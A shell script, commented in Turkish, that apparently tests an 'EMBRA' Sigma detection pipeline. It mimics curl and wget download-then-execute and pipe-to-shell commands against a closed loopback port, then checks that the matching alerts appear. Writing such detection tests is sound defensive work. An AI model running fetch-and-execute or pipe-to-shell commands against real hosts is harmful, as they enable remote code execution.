#!/bin/sh
# Güvenli EMBRA Sigma canlı simülasyonu.
# Yalnız loopback'teki kapalı bir porta bağlanmayı dener ve /tmp altında
# geçici, zararsız bir shell dosyası oluşturur. Root gerektirmez.

set -eu

API_BASE=${EMBRA_API:-http://127.0.0.1:8080}
WORKDIR=${TMPDIR:-/tmp}/embra-sim-$$
SINCE=$(date -u +%Y-%m-%dT%H:%M:%SZ)

cleanup() {
	rm -rf "$WORKDIR"
}
trap cleanup EXIT HUP INT TERM

require() {
	if ! command -v "$1" >/dev/null 2>&1; then
		echo "eksik komut: $1" >&2
		exit 1
	fi
}

require curl
require wget
require chmod
require sh
require bash

CURL_BIN=$(command -v curl)
WGET_BIN=$(command -v wget)
CHMOD_BIN=$(command -v chmod)

mkdir -p "$WORKDIR"
printf '%s\n' '#!/bin/sh' 'exit 0' >"$WORKDIR/payload.sh"

echo "[1/3] chmod +x /tmp sinyali"
"$CHMOD_BIN" +x "$WORKDIR/payload.sh"

echo "[2/3] curl indir + sh -c komut deseni (loopback kapalı port)"
sh -c "$CURL_BIN --connect-timeout 1 --max-time 1 -fsS http://127.0.0.1:9/payload -o $WORKDIR/curl-payload; sh -c true" \
	>/dev/null 2>&1 || true

echo "[3/3] wget /tmp + pipe-to-shell deseni (loopback kapalı port)"
# Dash son komutta kendi PID'sini sleep'e dönüştürebildiği için dış kabuk
# event'i kararsızlaşır. Bash pipeline'ı arka planda çalıştırırken built-in
# wait ile kendi PID'sinde kalır; eşzamanlı sleep yalnız güvenli yaşam payıdır.
bash -c "$WGET_BIN -q -T 1 -O $WORKDIR/wget-payload http://127.0.0.1:9/payload | sh & sleep 2 & wait" \
	>/dev/null 2>&1 || true

# Collector → detector → SQLite hattına kısa bir işleme payı ver.
sleep 2

if ! ALERTS=$(curl -fsS "$API_BASE/api/events?type=alert&since=$SINCE&limit=500"); then
	echo "EMBRA API okunamadı: $API_BASE" >&2
	echo "Simülasyon çalıştı ancak otomatik doğrulama yapılamadı." >&2
	exit 2
fi

FAILED=0
check_rule() {
	name=$1
	id=$2
	if printf '%s' "$ALERTS" | grep -Fq "$id"; then
		echo "  ✓ $name ($id)"
	else
		echo "  ✗ $name görülmedi ($id)" >&2
		FAILED=1
	fi
}

echo "Beklenen Sigma alarmları:"
check_rule "curl/wget download + execute" "a2d9e2f3-0f43-4c7a-bcd9-9acfc0d723aa"
check_rule "chmod sensitive directory" "6419afd1-3742-47a5-a7e6-b50386cd15f8"
check_rule "wget suspicious directory" "cf610c15-ed71-46e1-bdf8-2bd1a99de6c4"
check_rule "shell pipe to shell" "880973f3-9708-491c-a77b-2a35a1921158"

if [ "$FAILED" -ne 0 ]; then
	echo "Bazı sinyaller görülmedi; collector cmdline yakalama ve Sigma field mapping incelenmeli." >&2
	echo "İlgili process_exec kayıtları:" >&2
	if PROCESSES=$(curl -fsS "$API_BASE/api/events?type=process_exec&since=$SINCE&limit=500"); then
		if command -v jq >/dev/null 2>&1; then
			printf '%s' "$PROCESSES" | jq -r '
				.[]
				| select((.message // "") | test("embra-sim|wget|curl|chmod|sh -c|sleep"))
				| "  time=\(.time) pid=\(.pid // 0) binary=\(.binary // "-") message=\(.message // "-")"' >&2
		else
			echo "  jq yok; ham kayıt için: $API_BASE/api/events?type=process_exec&since=$SINCE&limit=500" >&2
		fi
	else
		echo "  process_exec kayıtları API'den okunamadı" >&2
	fi
	exit 1
fi

echo "Canlı Sigma simülasyonu başarılı."
